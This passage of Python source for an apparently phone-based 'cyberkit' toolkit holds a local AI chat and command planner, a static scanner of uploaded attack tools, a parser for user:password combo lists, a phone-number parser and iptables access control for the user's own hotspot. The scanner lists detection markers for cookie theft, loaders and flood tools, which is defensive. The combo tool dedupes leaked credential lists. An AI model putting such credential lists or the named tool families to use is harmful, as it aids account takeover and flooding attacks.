            emit("ram      %.0f MB available of %.1f GB" % (avail, total), "info")
            need = (size9 / 1073741824.0) if size9 else 9.7
            if need > avail / 1024.0 * 0.85:
                emit("verdict  a %.1f GB model will not fit in %.0f MB free RAM - "
                     "keep a 0.5B/1.5B Q4 model for this phone" % (need, avail), "err")
        emit("actions: status/ask/chat/remember/recall/forget/learn/learn_file/"
             "persona/models/train/vision/suggest", "info")
        return

    if action == "models":
        cands = _omni_candidates()
        if not cands:
            emit("no gguf files under ~/models or /storage/emulated/0/Download", "err")
            return
        active = _omni_model()
        for path, size, kind in cands:
            mark = " <- active" if path == active else ""
            note = " [projector only]" if kind == "projector" else ""
            emit("%8.0f MB  %-9s %s%s%s" %
                 (size / 1048576.0, kind, path, note, mark), "out")
        emit("mmproj is a vision projector, not weights; it needs the matching main gguf",
             "info")
        return

    if action in ("ask", "chat"):
        if not _ai_ready():
            emit("local model unavailable - run: python3 cyberkit.py omni action=status", "err")
            return
        if action == "chat":
            if not sys.stdin.isatty() or threading.current_thread() is not threading.main_thread():
                emit("chat needs a terminal. use action=ask q=...", "info")
                return
            p = _omni_persona()
            emit("omni chat as %s - /remember /recall /forget /learn /status /train /models"
                 % p.get("name"), "info")
            emit("blank line or Ctrl-D exits", "info")
            while True:
                try:
                    q = input("you> ").strip()
                except (EOFError, KeyboardInterrupt):
                    break
                if not q:
                    break
                low = q.lower()
                if low in ("exit", "quit"):
                    break
                if low.startswith("/remember "):
                    rid = _omni_remember(q[10:], category)
                    emit("remembered #%s" % rid, "ok")
                    continue
                if low == "/recall":
                    for mrow in _omni_recall("", limit=20):
                        emit("#%d [%s] %s" % (mrow["id"], mrow["category"], mrow["content"]), "out")
                    continue
                if low.startswith("/forget "):
                    try:
                        emit("deleted %d" % _omni_forget(q[8:]), "ok")
                    except Exception:
                        emit("usage: /forget <id>", "err")
                    continue
                if low.startswith("/learn "):
                    parts = q[7:].split(None, 1)
                    if len(parts) == 2:
                        ok = _omni_learn(parts[0], parts[1])
                        emit("knowledge added" if ok else "duplicate knowledge", "ok" if ok else "info")
                    else:
                        emit("usage: /learn <title> <content>", "err")
                    continue
                if low == "/status":
                    for line, tag in _ai_status_lines():
                        emit(line, tag)
                    continue
                if low == "/train":
                    ntr, nev, path = _omni_train_dataset()
                    emit("dataset %d train / %d eval -> %s" % (ntr, nev, path), "ok")
                    continue
                if low == "/models":
                    for path, size, kind in _omni_models_lines():
                        emit(path, "out")
                    continue
                _omni_log_turn("cyberkit", "user", q)
                ans = _omni_answer(q, max_tokens=260)
                _omni_log_turn("cyberkit", "assistant", ans or "")
                for line in textwrap.wrap(ans or "[no model output]", 84):
                    emit("%s> %s" % (p.get("name", "omni"), line), "ok")
            return
        if not q:
            emit("say something: omni action=ask q=\"what do you remember about my project?\"",
                 "err")
            return
        _omni_log_turn("cyberkit", "user", q)
        mems = _omni_recall(q, limit=3)
        know = _omni_knowledge(q, limit=1)
        emit("you> " + q, "info")
        if mems or know:
            emit("recall   %d memory hit(s), %d knowledge doc(s)" % (len(mems), len(know)),
                 "info")
            for mrow in mems[:2]:
                emit("         #%d [%s] %s" %
                     (mrow["id"], mrow["category"], mrow["content"][:90]), "info")
        plan = _ai_plan(q) if _ai_imperative(q) else None
        if plan:
            emit("command  " + _ai_cmd_text(plan), "ok")
        ans = _omni_answer(q, max_tokens=260)
        _omni_log_turn("cyberkit", "assistant", ans or "")
        if not ans and _AI_STATE.get("last_error"):
            emit("model error: " + str(_AI_STATE["last_error"])[:100], "err")
        for line in textwrap.wrap(ans or "[no model output]", 84):
            emit("omni> " + line, "ok" if ans else "err")
        return

    if action == "remember":
        if not content:
            emit("usage: omni action=remember content=\"...\" [category=..] [tags=..] [key=..]",
                 "err")
            return
        rid = _omni_remember(content, category=category, key=mkey or None, tags=tags)
        emit("remembered #%s [%s] %s" % (rid, category, content), "ok")
        return

    if action == "recall":
        rows = _omni_recall(q, category=None if category == "general" else category, limit=20)
        if not rows:
            emit("no memories matched", "info")
            return
        for mrow in rows:
            emit("#%-4d [%-10s] %s" % (mrow["id"], mrow["category"], mrow["content"]), "out")
            if mrow.get("tags"):
                emit("          tags: " + mrow["tags"], "info")
        return

    if action == "forget":
        if not mid:
            emit("usage: omni action=forget id=12", "err")
            return
        try:
            n = _omni_forget(mid)
            emit("deleted %d memory row(s)" % n, "ok" if n else "info")
        except Exception:
            emit("id must be a number", "err")
        return

    if action == "learn":
        if not title or not content:
            emit("usage: omni action=learn title=\"my project\" content=\"...\"", "err")
            return
        ok = _omni_learn(title, content, category)
        emit("knowledge added: " + title if ok else "already in knowledge base", "ok" if ok else "info")
        return

    if action == "learn_file":
        if not file:
            emit("usage: omni action=learn_file file=/path/to/file_or_dir", "err")
            return
        added, total = _omni_learn_path(file)
        emit("learned %d/%d files from %s" % (added, total, file), "ok" if added else "info")
        return

    if action == "persona":
        p = _omni_persona()
        if field and value:
            if field in ("traits", "skills"):
                p[field] = [x.strip() for x in value.split(";") if x.strip()]
            else:
                p[field] = value
            _omni_save(_OMNI_PERSONA_PATH, p)
            emit("persona updated: %s" % field, "ok")
        emit("name     %s" % p.get("name"), "out")
        emit("owner    %s" % p.get("owner"), "out")
        emit("voice    %s" % p.get("voice"), "out")
        emit("style    %s" % p.get("language_style"), "out")
        emit("traits   " + "; ".join(p.get("traits", [])), "out")
        emit("skills   " + "; ".join(p.get("skills", [])), "out")
        if p.get("extra"):
            emit("extra    %s" % p["extra"], "out")
        emit("set with: omni action=persona field=name value=\"Nova\"", "info")
        return

    if action == "train":
        if file:
            added, total = _omni_learn_path(file)
            emit("ingested %d/%d files before training" % (added, total), "info")
        ntr, nev, path = _omni_train_dataset()
        emit("train    %d samples -> %s" % (ntr, path), "ok")
        emit("eval     %d samples" % nev, "info")
        emit("next     fine-tune with the JSON config in %s, then point "
             "CYBERKIT_OMNI_MODEL at the gguf" % _OMNI_TRAIN_DIR, "info")
        return

    if action == "vision":
        ok, why = _omni_vision_check()
        if not ok:
            emit("vision unavailable: " + why, "err")
            proj = _omni_mmproj()
            if proj:
                emit("projector %s is present, but it is useless without the matching "
                     "main 9B gguf" % os.path.basename(proj), "info")
            return
        if not image:
            emit("usage: omni action=vision image=/path.jpg q=\"what is this?\"", "err")
            return
        out, why = _omni_vision_run(image, q)
        if out:
            for line in textwrap.wrap(out, 84):
                emit("vision> " + line, "ok")
        else:
            emit("vision failed: " + why, "err")
        return

    if action == "suggest":
        if not q:
            emit("usage: omni action=suggest q=\"scan 10.0.0.1 top ports\"", "err")
            return
        plan = _ai_plan(q)
        if not plan:
            emit("no module matched - try python3 cyberkit.py --list", "err")
            return
        emit("intent   " + plan["key"], "info")
        emit("command  " + _ai_cmd_text(plan), "ok")
        tool = TOOL_BY_KEY[plan["key"]]
        emit("about    " + HELP.get(plan["key"], "")[:240], "info")
        emit("why      the planner matched %r from the registry, not from the model" % q,
             "info")
        if (cfg.get("run") or "").strip().upper() == "YES":
            emit("executing through " + plan["key"], "info")
            tool["func"](plan["cfg"], emit)
        else:
            emit("add run=YES to execute it, or copy the command", "info")
        return

    emit("action must be status/ask/chat/remember/recall/forget/learn/learn_file/"
         "persona/models/train/vision/suggest", "err")


def _omni_models_lines():
    for path, size, kind in _omni_candidates():
        yield path


# --------------------------------------------------------------------------------------
# LAB - static analysis + parsers for supplied tool drops (nothing is executed)
# --------------------------------------------------------------------------------------
_LAB_UPLOADS = os.path.join(_AI_HOME, ".antigem", "uploads")
_LAB_MARKERS = [
    ("marshal", 3, "marshal loader"),
    ("__import__(bytes", 5, "decoded imports"),
    ("exec(", 3, "dynamic exec"),
    ("eval(", 2, "dynamic eval"),
    ("base64", 2, "base64 blob"),
    ("zlib", 2, "zlib blob"),
    ("TracerPid", 4, "anti-debug"),
    ("LD_PRELOAD", 4, "preload hook"),
    ("27042", 3, "frida port"),
    ("subprocess", 1, "shell exec"),
    ("socket.", 1, "raw sockets"),
    ("getcookie", 2, "cookie theft"),
    ("AccessToken", 2, "token handling"),
]
_LAB_FAMILY = [
    ("ddos", "DDoS/flood"), ("flood", "DDoS/flood"), ("stresser", "DDoS/flood"),
    ("sms", "SMS/call flood"), ("bomber", "SMS/call flood"), ("call", "SMS/call flood"),
    ("combo", "credential combo"), ("checker", "credential checker"),
    ("report", "mass report"), ("facebook", "facebook tool"), ("cookie", "session tool"),
    ("token", "token tool"), ("scraper", "scraper"), ("osint", "osint"),
]
_PHONE_CC = {
    "1": "US/CA", "7": "RU/KZ", "20": "EG", "27": "ZA", "30": "GR", "31": "NL",
    "32": "BE", "33": "FR", "34": "ES", "36": "HU", "39": "IT", "40": "RO",
    "41": "CH", "43": "AT", "44": "UK", "45": "DK", "46": "SE", "47": "NO",
    "48": "PL", "49": "DE", "51": "PE", "52": "MX", "54": "AR", "55": "BR",
    "56": "CL", "57": "CO", "58": "VE", "60": "MY", "61": "AU", "62": "ID",
    "63": "PH", "64": "NZ", "65": "SG", "66": "TH", "81": "JP", "82": "KR",
    "84": "VN", "86": "CN", "90": "TR", "91": "IN", "92": "PK", "94": "LK",
    "95": "MM", "98": "IR", "212": "MA", "213": "DZ", "216": "TN", "218": "LY",
    "234": "NG", "254": "KE", "255": "TZ", "256": "UG", "263": "ZW", "351": "PT",
    "353": "IE", "358": "FI", "370": "LT", "371": "LV", "372": "EE", "380": "UA",
    "420": "CZ", "421": "SK", "880": "BD", "886": "TW", "966": "SA", "971": "AE",
    "972": "IL", "977": "NP",
}


def _lab_entropy(data):
    if not data:
        return 0.0
    counts = {}
    for b in data[:262144]:
        counts[b] = counts.get(b, 0) + 1
    n = float(sum(counts.values()))
    return -sum((c / n) * math.log(c / n, 2) for c in counts.values())


def _lab_imports(tree):
    names = set()
    for node in ast.walk(tree):
        if isinstance(node, ast.Import):
            for a in node.names:
                names.add(a.name.split(".")[0])
        elif isinstance(node, ast.ImportFrom) and node.module:
            names.add(node.module.split(".")[0])
    return sorted(names)


def _lab_scan_file(path):
    r = {"path": path, "size": os.path.getsize(path), "kind": "data",
         "sha": "", "score": 0, "flags": [], "imports": [], "family": "",
         "note": "", "entries": 0}
    try:
        with open(path, "rb") as f:
            raw = f.read(2 * 1024 * 1024)
        r["sha"] = hashlib.sha256(raw).hexdigest()
    except Exception as e:
        r["note"] = repr(e)
        return r
    ext = os.path.splitext(path)[1].lower()
    low = raw.decode("utf-8", "ignore").lower()
    for needle, family in _LAB_FAMILY:
        if needle in os.path.basename(path).lower() or needle in low:
            r["family"] = family
            break
    if ext == ".zip" or raw[:2] == b"PK":
        r["kind"] = "zip"
        try:
            with zipfile.ZipFile(path) as z:
                names = z.namelist()
            r["entries"] = len(names)
            r["imports"] = [n for n in names if not n.startswith("__MACOSX")][:12]
            joined = " ".join(names).lower()
            for needle in ("flood", "ddos", "attack", "cloudflare", "stress"):
                if needle in joined:
                    r["score"] += 5
                    r["flags"].append("attack toolkit: " + needle)
            if "node_modules/" in joined:
                r["flags"].append("bundled node_modules")
        except Exception as e:
            r["note"] = repr(e)
        return r
    if ext == ".py":
        r["kind"] = "python"
        try:
            tree = ast.parse(raw)
            r["imports"] = _lab_imports(tree)
        except Exception as e:
            r["note"] = "parse: " + repr(e)
    elif ext in (".js", ".mjs", ".cjs"):
        r["kind"] = "javascript"
    for needle, weight, label in _LAB_MARKERS:
        if needle in low:
            r["score"] += weight
            r["flags"].append(label)
    ent = _lab_entropy(raw)
    if ent > 7.4 and len(raw) > 4096:
        r["score"] += 2
        r["flags"].append("high entropy %.2f" % ent)
    longest = max((len(x) for x in low.splitlines()), default=0)
    if longest > 2000:
        r["score"] += 2
        r["flags"].append("very long line %d" % longest)
    return r


def _lab_verdict(score):
    if score >= 8:
        return "QUARANTINE", 4
    if score >= 4:
        return "SUSPICIOUS", 3
    if score >= 1:
        return "REVIEW", 5
    return "PLAIN", 3


def t_scriptscan(cfg, emit):
    action = (cfg.get("action") or "scan").strip().lower()
    root = os.path.expanduser((cfg.get("path") or _LAB_UPLOADS).strip())
    if not os.path.exists(root):
        emit("path not found: " + root, "err")
        return
    if os.path.isfile(root):
        files = [root]
    else:
        files = []
        for base, dirs, names in os.walk(root):
            dirs[:] = [d for d in dirs if d not in (".git", "__pycache__")]
            for n in names:
                p = os.path.join(base, n)
                try:
                    if os.path.getsize(p) <= 32 * 1024 * 1024:
                        files.append(p)
                except OSError:
                    pass
            if len(files) >= 200:
                break
    if action == "list":
        for p in files[:200]:
            emit("%8.1f KB  %s" % (os.path.getsize(p) / 1024.0, p), "out")
        emit("%d files (nothing was executed)" % len(files), "info")
        return
    emit("scanning %d file(s) under %s - static only, nothing executed"
         % (len(files), root), "info")
    total = {"quarantine": 0, "suspicious": 0, "review": 0, "plain": 0}
    for p in files[:60]:
        try:
            r = _lab_scan_file(p)
        except Exception as e:
            emit("skip %s: %r" % (p, e), "err")
            continue
        verdict, pair = _lab_verdict(r["score"])
        key = verdict.lower()
        total[key] = total.get(key, 0) + 1
        tag = "err" if verdict == "QUARANTINE" else ("warn" if verdict == "SUSPICIOUS" else "out")
        emit("%-10s %6.1f KB  %-9s %s" %
             (verdict, r["size"] / 1024.0, r["kind"], os.path.basename(p)), tag)
        if r["family"]:
            emit("           family: " + r["family"], "info")
        if r["flags"]:
            emit("           flags:  " + ", ".join(r["flags"][:6]), "info")
        if r["kind"] == "zip":
            emit("           archive: %d entries" % r["entries"], "info")
            if r["imports"]:
                emit("           files:   " + ", ".join(os.path.basename(x) for x in r["imports"][:8]),
                     "info")
        elif r["imports"]:
            emit("           imports: " + ", ".join(r["imports"][:10]), "info")
        if r["note"]:
            emit("           note:    " + r["note"][:120], "info")
        emit("           sha256:  " + r["sha"][:32] + "...", "info")
    emit("summary  quarantine=%d suspicious=%d review=%d plain=%d" %
         (total["quarantine"], total["suspicious"], total["review"], total["plain"]),
         "err" if total["quarantine"] else "ok")
    emit("verdicts are heuristic; quarantined files are never run by cyberkit", "info")


def _lab_read_lines(path, cap=200000):
    with open(path, "r", encoding="utf-8", errors="ignore") as f:
        for i, line in enumerate(f):
            if i >= cap:
                break
            yield line


def t_combo(cfg, emit):
    action = (cfg.get("action") or "stats").strip().lower()
    path = os.path.expanduser((cfg.get("file") or "").strip())
    if not path or not os.path.isfile(path):
        emit("usage: combo file=/path/combo.txt action=stats|dedupe|domains", "err")
        return
    seen, domains, malformed = set(), {}, 0
    total = 0
    weak = 0
    for line in _lab_read_lines(path):
        s = line.strip()
        if not s or s.startswith("#"):
            continue
        if ":" not in s:
            malformed += 1
            continue
        user, pw = s.split(":", 1)
        user, pw = user.strip(), pw.strip()
        if not user or not pw:
            malformed += 1
            continue
        total += 1
        seen.add(user.lower() + ":" + pw)
        if "@" in user:
            d = user.rsplit("@", 1)[1].lower()
            domains[d] = domains.get(d, 0) + 1
        if len(pw) < 8:
            weak += 1
    if action == "domains":
        for d, n in sorted(domains.items(), key=lambda x: -x[1])[:40]:
            emit("%6d  %s" % (n, d), "out")
        return
    if action == "dedupe":
        out = os.path.expanduser((cfg.get("output") or
                                  os.path.join(_AI_HOME, "cyberkit", "combos", "deduped.txt")).strip())
        os.makedirs(os.path.dirname(out), exist_ok=True)
        written = set()
        with open(out, "w", encoding="utf-8") as f:
            for line in _lab_read_lines(path):
                s = line.strip()
                if ":" not in s or s.startswith("#"):
                    continue
                u, p = s.split(":", 1)
                k = u.strip().lower() + ":" + p.strip()
                if k in written:
                    continue
                written.add(k)
                f.write(u.strip() + ":" + p.strip() + "\n")
        try:
            os.chmod(out, 0o600)
        except Exception:
            pass
        emit("wrote %d unique entries to %s" % (len(written), out), "ok")
        return
    emit("lines      %d" % total, "out")
    emit("unique     %d" % len(seen), "ok")
    emit("duplicates %d" % max(0, total - len(seen)), "info")
    emit("malformed  %d" % malformed, "info")
    emit("short pw   %d (<8 chars)" % weak, "info")
    emit("domains    %d" % len(domains), "info")
    for d, n in sorted(domains.items(), key=lambda x: -x[1])[:10]:
        emit("           %6d  %s" % (n, d), "info")
    emit("offline parse only - no login attempts are made", "info")


def _lab_phone(raw):
    s = (raw or "").strip()
    digits = re.sub(r"\D", "", s)
    if not digits:
        return None
    if s.startswith("+") or s.startswith("00"):
        pass
    elif digits.startswith("0"):
        digits = "63" + digits[1:]
    country = ""
    for n in (3, 2, 1):
        if digits[:n] in _PHONE_CC:
            country = _PHONE_CC[digits[:n]]
            break
    if not country:
        return None
    e164 = "+" + digits
    ok = 8 <= len(digits) <= 15
    return {"input": s, "e164": e164, "country": country,
            "national": digits[len(digits) - min(10, len(digits)):], "valid": ok}


def t_phonelab(cfg, emit):
    action = (cfg.get("action") or "parse").strip().lower()
    one = (cfg.get("number") or "").strip()
    path = os.path.expanduser((cfg.get("file") or "").strip())
    if action == "batch" or path:
        if not path or not os.path.isfile(path):
            emit("usage: phonelab action=batch file=/path/numbers.txt", "err")
            return
        good = bad = 0
        countries = {}
        for line in _lab_read_lines(path, 100000):
            r = _lab_phone(line)
            if not r or not r["valid"]:
                if line.strip():
                    bad += 1
                continue
            good += 1
            countries[r["country"]] = countries.get(r["country"], 0) + 1
        emit("valid      %d" % good, "ok")
        emit("invalid    %d" % bad, "err" if bad else "info")
        for c, n in sorted(countries.items(), key=lambda x: -x[1]):
            emit("           %6d  %s" % (n, c), "info")
        return
    if not one:
        emit("usage: phonelab number=+639171234567", "err")
        return
    r = _lab_phone(one)
    if not r:
        emit("could not parse a country code from %r" % one, "err")
        return
    emit("input      " + r["input"], "out")
    emit("e164       " + r["e164"], "ok" if r["valid"] else "err")
    emit("country    " + r["country"], "info")
    emit("national   " + r["national"], "info")
    emit("valid      " + ("yes" if r["valid"] else "no"), "ok" if r["valid"] else "err")
    emit("parser only - no SMS or call is sent", "info")


# --------------------------------------------------------------------------------------
# v3.8 - CTRL: network access control over the devices on your own access point
# --------------------------------------------------------------------------------------
# These modules manage the network you already own: who is on it, and how much
# of it each device gets. The enforcement point is the router itself - the
# firewall and traffic shaper on the phone's own AP interface. Nothing here
# touches a device's data or installs anything on it.
_CTRL_DIR = os.path.join(_AI_HOME, ".cyberkit")
_CTRL_ROSTER = os.path.join(_CTRL_DIR, "roster.json")
_CTRL_RULES = os.path.join(_CTRL_DIR, "acl.json")

# OUI prefixes for the vendor column. Small and offline on purpose.
_CTRL_OUI = {
    "00:1a:11": "Google", "3c:5a:b4": "Google", "f4:f5:e8": "Google",
    "00:03:93": "Apple", "a4:83:e7": "Apple", "f0:18:98": "Apple",
    "3c:15:c2": "Apple", "a0:8e:0a": "Apple", "00:1b:63": "Apple",
    "d0:81:7a": "Apple", "ac:bc:32": "Apple", "b8:e8:56": "Apple",
    "d8:3a:dd": "Apple", "dc:a6:32": "Espressif",
    "00:16:3e": "Samsung", "78:1f:db": "Samsung", "5c:0a:5b": "Samsung",
    "34:be:00": "Samsung", "ec:21:9e": "Samsung", "8c:79:f5": "Samsung",
    "64:09:80": "Samsung", "e8:50:8b": "Samsung", "fc:fc:48": "Samsung",
    "00:16:6c": "Samsung", "e0:63:da": "Huawei", "48:db:50": "Huawei",
    "d4:6a:a8": "Huawei", "50:02:91": "Xiaomi", "64:b4:73": "Xiaomi",
    "7c:49:eb": "Xiaomi", "78:11:dc": "Xiaomi", "a4:2b:b0": "Xiaomi",
    "00:1e:10": "Linksys", "c0:c1:c0": "Cisco", "00:26:5a": "D-Link",
    "1c:af:f7": "D-Link", "00:1f:3f": "Intel", "94:65:9c": "Intel",
    "3c:97:0e": "Wistron", "a8:54:36": "Espressif", "b4:e6:2d": "Espressif",
    "24:0a:c4": "Espressif", "00:13:a9": "Realtek", "52:54:00": "Realtek",
    "00:1d:7e": "Sony", "00:0c:29": "VMware", "00:50:56": "VMware",
}


def _ctrl_vendor(mac):
    m = (mac or "").lower().replace("-", ":")
    for prefix in sorted(_CTRL_OUI, key=len, reverse=True):
        if m.startswith(prefix):
            return _CTRL_OUI[prefix]
    return ""


def _ctrl_valid_mac(mac):
    parts = (mac or "").strip().lower().replace("-", ":").split(":")
    return len(parts) == 6 and all(len(p) == 2 and
                                   all(c in "0123456789abcdef" for c in p) for p in parts)


def _ctrl_ap_iface():
    """The interface of the running soft AP, if there is one."""
    if os.path.exists(_SOFTAP_STATE):
        try:
            with open(_SOFTAP_STATE) as f:
                state = json.load(f)
            if state.get("iface"):
                return state["iface"]
        except Exception:
            pass
    rc, out, _ = _run_sh("ip -o link show 2>/dev/null | grep -o 'ap[0-9]*' | head -1",
                         root=True, timeout=8)
    if out.strip():
        return out.strip().splitlines()[0]
    return ""


def _ctrl_arp_table():
    """MAC -> IP from the kernel ARP cache."""
    rows = {}
    try:
        with open("/proc/net/arp") as f:
            lines = f.readlines()[1:]
    except Exception:
        return rows
    for line in lines:
        p = line.split()
        if len(p) < 6:
            continue
        ip, mac, dev = p[0], p[3].lower(), p[5]
        if mac in ("00:00:00:00:00:00", "incomplete"):
            continue
        rows.setdefault(mac, {"ip": ip, "iface": dev, "mac": mac})
    return rows


def _ctrl_leases(path=None):
    """Parse a dnsmasq lease file: <expiry> <mac> <ip> <hostname> <clientid>."""
    out = []
    path = path or _SOFTAP_LEASES
    try:
        with open(path, "r", errors="ignore") as f:
            for line in f:
                p = line.split()
                if len(p) >= 4 and _ctrl_valid_mac(p[1]):
                    out.append({"mac": p[1].lower(), "ip": p[2],
                                "host": p[3], "expiry": p[0]})
    except Exception:
        pass
    return out


def _ctrl_neigh(iface=None):
    """Kernel neighbour table, richer than /proc/net/arp (includes FAILED)."""
    rows = []
    cmd = "ip neigh show" + (" dev %s" % shlex.quote(iface) if iface else "")
    rc, out, _ = _run_sh(cmd, root=True, timeout=10)
    for line in (out or "").splitlines():
        p = line.split()
        if len(p) < 5 or not _ctrl_valid_mac(p[4]):
            continue
        rows.append({"ip": p[0], "mac": p[4].lower(), "dev": p[2],
                     "state": p[-1].upper()})
    return rows


def _ctrl_roster_read():
    try:
        with open(_CTRL_ROSTER) as f:
            data = json.load(f)
        if isinstance(data, dict):
            return data
    except Exception:
        pass
    return {}


def _ctrl_roster_write(data):
    try:
        os.makedirs(_CTRL_DIR, exist_ok=True)
        with open(_CTRL_ROSTER, "w") as f:
            json.dump(data, f, indent=1)
        _ctrl_fix_owner(_CTRL_ROSTER)
        return True
    except Exception:
        return False


def _ctrl_fix_owner(path, is_dir=False):
    """A root-elevated write must be handed back to the user, or the next
    unprivileged write fails with EACCES."""
    try:
        if hasattr(os, "geteuid") and os.geteuid() != 0:
            return
        uid = os.environ.get("CYBERKIT_UID", "").strip()
        if not uid:
            return
        os.chown(path, int(uid), int(uid))
        # a directory needs the execute bit to be traversable
        os.chmod(path, 0o700 if is_dir else 0o600)
    except Exception:
        pass


def _ctrl_rules_read():
    try:
        with open(_CTRL_RULES) as f:
            data = json.load(f)
        if isinstance(data, dict):
            data.setdefault("blocked", [])
            data.setdefault("quota_kbps", {})
            data.setdefault("isolated", [])
            return data
    except Exception:
        pass
    return {"blocked": [], "quota_kbps": {}, "isolated": []}


def _ctrl_rules_write(rules):
    try:
        os.makedirs(_CTRL_DIR, exist_ok=True)
        _ctrl_fix_owner(_CTRL_DIR, is_dir=True)
        with open(_CTRL_RULES, "w") as f:
            json.dump(rules, f, indent=1)
        _ctrl_fix_owner(_CTRL_RULES)
        return True
    except Exception:
        return False


def _ctrl_collect(iface=None):
    """Merge every device we can see into one roster."""
    devices = {}
    for mac, row in _ctrl_arp_table().items():
        devices[mac] = {"mac": mac, "ip": row["ip"], "iface": row["iface"],
                        "host": "", "vendor": _ctrl_vendor(mac), "src": "arp"}
    for row in _ctrl_neigh(iface):
        mac = row["mac"]
        d = devices.setdefault(mac, {"mac": mac, "ip": row["ip"], "iface": row["dev"],
                                     "host": "", "vendor": _ctrl_vendor(mac),
                                     "src": "neigh"})
        d["state"] = row["state"]
    for row in _ctrl_leases():
        mac = row["mac"]
        d = devices.setdefault(mac, {"mac": mac, "ip": row["ip"], "iface": "",
                                     "host": "", "vendor": _ctrl_vendor(mac),
                                     "src": "dhcp"})
        d["host"] = d.get("host") or row["host"]
        d["expiry"] = row["expiry"]
    return devices


def _ctrl_iptables(action, mac=None, iface=None, extra=""):
    """Manage the per-device firewall rules in a dedicated chain."""
    chain = "CYBERKIT_CTRL"
    cmd = ("iptables -N %s 2>/dev/null; "
           "iptables -C FORWARD -j %s 2>/dev/null || iptables -I FORWARD 1 -j %s"
           % (chain, chain, chain))
    if action == "ensure":
        return _run_sh(cmd, root=True, timeout=12)
    if not mac:
        return None, None
    if action == "block":
        rc, out, err = _run_sh(
            "iptables -C %s -m mac --mac-source %s -j DROP 2>/dev/null || "
            "iptables -I %s -m mac --mac-source %s -j DROP" %
            (chain, shlex.quote(mac), chain, shlex.quote(mac)),
            root=True, timeout=12)
        return rc, (err or out)
    if action == "allow":
        rc, out, err = _run_sh(
            "iptables -D %s -m mac --mac-source %s -j DROP 2>/dev/null; true" %
            (chain, shlex.quote(mac)), root=True, timeout=12)
        return rc, (err or out)
    if action == "isolate":
        rc, out, err = _run_sh(
            "iptables -C %s -m mac --mac-source %s -d 192.168.0.0/16 -j DROP "
            "2>/dev/null || iptables -I %s -m mac --mac-source %s "
            "-d 192.168.0.0/16 -j DROP" %
            (chain, shlex.quote(mac), chain, shlex.quote(mac)),
            root=True, timeout=12)
        return rc, (err or out)
    if action == "unisolate":
        rc, out, err = _run_sh(
            "iptables -D %s -m mac --mac-source %s -d 192.168.0.0/16 -j DROP "
            "2>/dev/null; true" % (chain, shlex.quote(mac)),
            root=True, timeout=12)
        return rc, (err or out)
    if action == "unquota":
        hl = "ck_%s" % mac.replace(":", "")
        rc, out, err = _run_sh(
            "iptables -D %s -m mac --mac-source %s -m hashlimit "
            "--hashlimit-above 1/sec --hashlimit-burst 1 --hashlimit-mode srcip "
            "--hashlimit-name %s -j DROP 2>/dev/null; true" %
            (chain, shlex.quote(mac), hl), root=True, timeout=12)
        return rc, (err or out)
    if action == "flush":
        rc, out, err = _run_sh("iptables -F %s 2>/dev/null; true" % chain,
                               root=True, timeout=12)
        return rc, (err or out)
    return None, None


def _ctrl_quota(mac, kbps, iface):
    """Cap a device's bandwidth.

    Preferred: tc ingress policing (true byte-rate cap).
    Fallback: iptables hashlimit (packet-rate cap). Many Android kernels do
    not expose the tc filter classes cyberkit needs, so the fallback is what
    actually runs on a phone - it throttles by dropping packets over the
    limit, which is what a bandwidth cap looks like from the device's side.
    """
    if not _ctrl_valid_mac(mac):
        return False, "bad mac"
    if kbps <= 0:
        _ctrl_iptables("unquota", mac)
        if iface and _have("tc"):
            _run_sh("tc filter del dev %s parent ffff: protocol ip prio 1 2>/dev/null; true"
                    % shlex.quote(iface), root=True, timeout=10)
        return True, "quota cleared"
    chain = "CYBERKIT_CTRL"
    # packet budget derived from the byte budget (assume ~800 byte packets)
    pps = max(1, int(kbps * 1000 / 8 / 800))
    burst = max(10, pps * 2)
    hl = "ck_%s" % mac.replace(":", "")
    cmd = ("iptables -D %s -m mac --mac-source %s -m hashlimit "
           "--hashlimit-above %d/sec --hashlimit-burst %d --hashlimit-mode srcip "
           "--hashlimit-name %s -j DROP 2>/dev/null; true; "
           "iptables -I %s -m mac --mac-source %s -m hashlimit "
           "--hashlimit-above %d/sec --hashlimit-burst %d --hashlimit-mode srcip "
           "--hashlimit-name %s -j DROP"
           % (chain, shlex.quote(mac), pps, burst, hl,
              chain, shlex.quote(mac), pps, burst, hl))
    rc, out, err = _run_sh(cmd, root=True, timeout=12)
    if rc != 0:
        return False, (err or out or "iptables failed").strip()[:140]
    # if tc can do a real byte cap, use it as well
    if iface and _have("tc"):
        rate = "%dkbit" % int(kbps)
        burst = "%dk" % max(16, int(kbps / 8))
        _run_sh("tc filter add dev %s parent ffff: protocol ip prio 1 u32 "
                "match u32 %s %s at 16 police rate %s burst %s drop"
                % (shlex.quote(iface), shlex.quote(mac), shlex.quote(mac), rate, burst),
                root=True, timeout=10)
    return True, "capped near %d kbit/s (%d pkt/s)" % (int(kbps), pps)


def t_ctrl(cfg, emit):
    action = (cfg.get("action") or "status").strip().lower()
    mac = (cfg.get("mac") or "").strip().lower()
    host = (cfg.get("host") or "").strip()
    iface = (cfg.get("iface") or "").strip() or _ctrl_ap_iface()
    kbps = _intval(cfg, "kbps", 0, 0, 1000000)
    rules = _ctrl_rules_read()

    if action in ("status", "roster", "list"):
        devices = _ctrl_collect(iface)
        if not devices:
            emit("no devices seen yet - start the AP or connect a client", "info")
        else:
            emit("device roster (%d)  ap-iface=%s" % (len(devices), iface or "-"), "info")
            emit("%-18s %-16s %-12s %-11s %s" %
                 ("MAC", "IP", "VENDOR", "HOST", "STATE"), "info")
            for m, d in sorted(devices.items(), key=lambda x: (x[1].get("ip") or "")):
                flags = []
                if m in rules.get("blocked", []):
                    flags.append("BLOCKED")
                if m in rules.get("isolated", []):
                    flags.append("ISOLATED")
                if m in rules.get("quota_kbps", {}):
                    flags.append("%dkbps" % rules["quota_kbps"][m])
                emit("%-18s %-16s %-12s %-11s %s" %
                     (m, d.get("ip", "-"), (d.get("vendor") or "-")[:12],
                      (d.get("host") or "-")[:11],
                      " ".join(flags) or d.get("state", "-")), "out")
            emit("", "info")
            emit("rules file: %s" % _CTRL_RULES, "info")
            emit("roster file: %s" % _CTRL_ROSTER, "info")
        return

    if action == "watch":
        secs = _intval(cfg, "seconds", 30, 3, 3600)
        emit("watching %ds - new devices are reported as they appear" % secs, "info")
        seen = {}
        end = time.time() + secs
        while time.time() < end:
            for m, d in _ctrl_collect(iface).items():
                if m not in seen:
                    seen[m] = d
                    emit("+ %-18s %-16s %s" %
                         (m, d.get("ip", "-"), d.get("vendor", "")), "ok")
            time.sleep(2)
        emit("watch finished - %d device(s) seen" % len(seen), "info")
        return

    if action == "block":
        if not _ctrl_valid_mac(mac):
